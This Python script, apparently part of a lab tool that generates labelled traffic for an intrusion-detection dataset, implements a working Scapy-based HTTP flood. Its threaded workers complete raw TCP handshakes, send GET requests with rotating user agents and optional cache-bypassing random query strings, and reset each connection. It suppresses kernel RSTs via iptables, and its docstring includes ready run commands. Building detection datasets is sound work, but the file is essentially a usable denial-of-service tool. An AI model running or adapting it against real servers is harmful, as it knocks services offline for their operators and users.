"""
HTTP Flood generator (application layer) — Scapy.

Each worker repeatedly:
  1. completes a real TCP handshake with Scapy (SYN -> SYN-ACK -> ACK)
  2. sends one or more HTTP GET requests on that connection
  3. closes it with RST+ACK and starts again
The victim's Apache answers every request, so its resources are exhausted.

Because Scapy (not the Kali kernel) owns these connections, the kernel's own
RSTs are dropped with iptables during the attack (removed automatically).

Examples (on Kali, from the repo root):
  sudo python3 traffic_gen/httpflood.py --session httpflood_01 --rate 100 --duration 60
  sudo python3 traffic_gen/httpflood.py --session httpflood_02 --rate 300 --workers 16 --requests 5
  sudo python3 traffic_gen/httpflood.py --session httpflood_03 --rate 30 --random-paths   # low and slow
"""
import random
import threading
import time

from common import RateLimiter, base_parser, check_environment, drop_kernel_rst, write_label

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "curl/8.11.0",
    "python-requests/2.32.3",
]
PATHS = ["/", "/index.html", "/icons/ubuntu-logo.png"]


def http_request(host, path):
    return (f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {random.choice(USER_AGENTS)}\r\n"
            "Accept: */*\r\n"
            "Connection: keep-alive\r\n\r\n").encode()


def one_connection(sock, IP, TCP, args):
    """One Scapy TCP connection with N HTTP requests. Returns the number of requests sent."""
    sport = random.randint(1024, 65535)
    isn = random.getrandbits(32)
    syn = IP(dst=args.target) / TCP(sport=sport, dport=args.dport, flags="S", seq=isn,
                                    window=64240, options=[("MSS", 1460)])
    synack = sock.sr1(syn, timeout=1, verbose=0)
    if synack is None or TCP not in synack or (int(synack[TCP].flags) & 0x12) != 0x12:
        return 0
    seq, ack = isn + 1, synack[TCP].seq + 1
    sock.send(IP(dst=args.target) / TCP(sport=sport, dport=args.dport, flags="A", seq=seq, ack=ack))
    for _ in range(args.requests):
        path = random.choice(PATHS)
        if args.random_paths:
            path = f"/?id={random.getrandbits(32)}"      # bypasses caches
        data = http_request(args.target, path)
        sock.send(IP(dst=args.target) / TCP(sport=sport, dport=args.dport, flags="PA",
                                            seq=seq, ack=ack) / data)
        seq += len(data)
    time.sleep(0.02)                                       # let Apache start answering
    sock.send(IP(dst=args.target) / TCP(sport=sport, dport=args.dport, flags="RA", seq=seq, ack=ack))
    return args.requests


def worker(args, stop_at, counters, lock):
    from scapy.all import IP, TCP, conf
    sock = conf.L3socket(iface=args.iface)
    limiter = RateLimiter(args.rate / args.workers)
    try:
        while time.time() < stop_at and not counters["stop"]:
            sent = one_connection(sock, IP, TCP, args)
            with lock:
                counters["connections"] += 1
                counters["requests"] += sent
                counters["failed"] += 0 if sent else 1
            limiter.wait()
    finally:
        sock.close()


def main():
    p = base_parser("Scapy HTTP flood generator (label: HTTP_Flood)", default_duration=60)
    p.add_argument("--dport", type=int, default=80)
    p.add_argument("--rate", type=float, default=100, help="connections per second (all workers)")
    p.add_argument("--workers", type=int, default=8, help="parallel threads")
    p.add_argument("--requests", type=int, default=1, help="HTTP requests per connection")
    p.add_argument("--random-paths", action="store_true", help="random query string on every request")
    args = p.parse_args()
    src = check_environment(args)

    counters = {"connections": 0, "requests": 0, "failed": 0, "stop": False}
    lock = threading.Lock()
    start = time.time()
    stop_at = start + args.duration
    print(f"[httpflood] {src} -> {args.target}:{args.dport}, {args.rate} conn/s, "
          f"{args.workers} workers, {args.requests} req/conn, {args.duration}s")
    try:
        with drop_kernel_rst(args.target, args.dport):
            threads = [threading.Thread(target=worker, args=(args, stop_at, counters, lock), daemon=True)
                       for _ in range(args.workers)]
            for t in threads:
                t.start()
            while any(t.is_alive() for t in threads):
                time.sleep(0.5)
    except KeyboardInterrupt:
        counters["stop"] = True
        print("\n[httpflood] stopping...")
        time.sleep(1.5)
    finally:
        stop = time.time()
        print(f"[httpflood] {counters['connections']} connections, {counters['requests']} requests, "
              f"{counters['failed']} failed handshakes in {stop - start:.1f}s")
        write_label(args, "HTTP_Flood", src, start, stop, "httpflood",
                    f"rate={args.rate} workers={args.workers} requests={args.requests} "
                    f"random_paths={args.random_paths}")


if __name__ == "__main__":
    main()
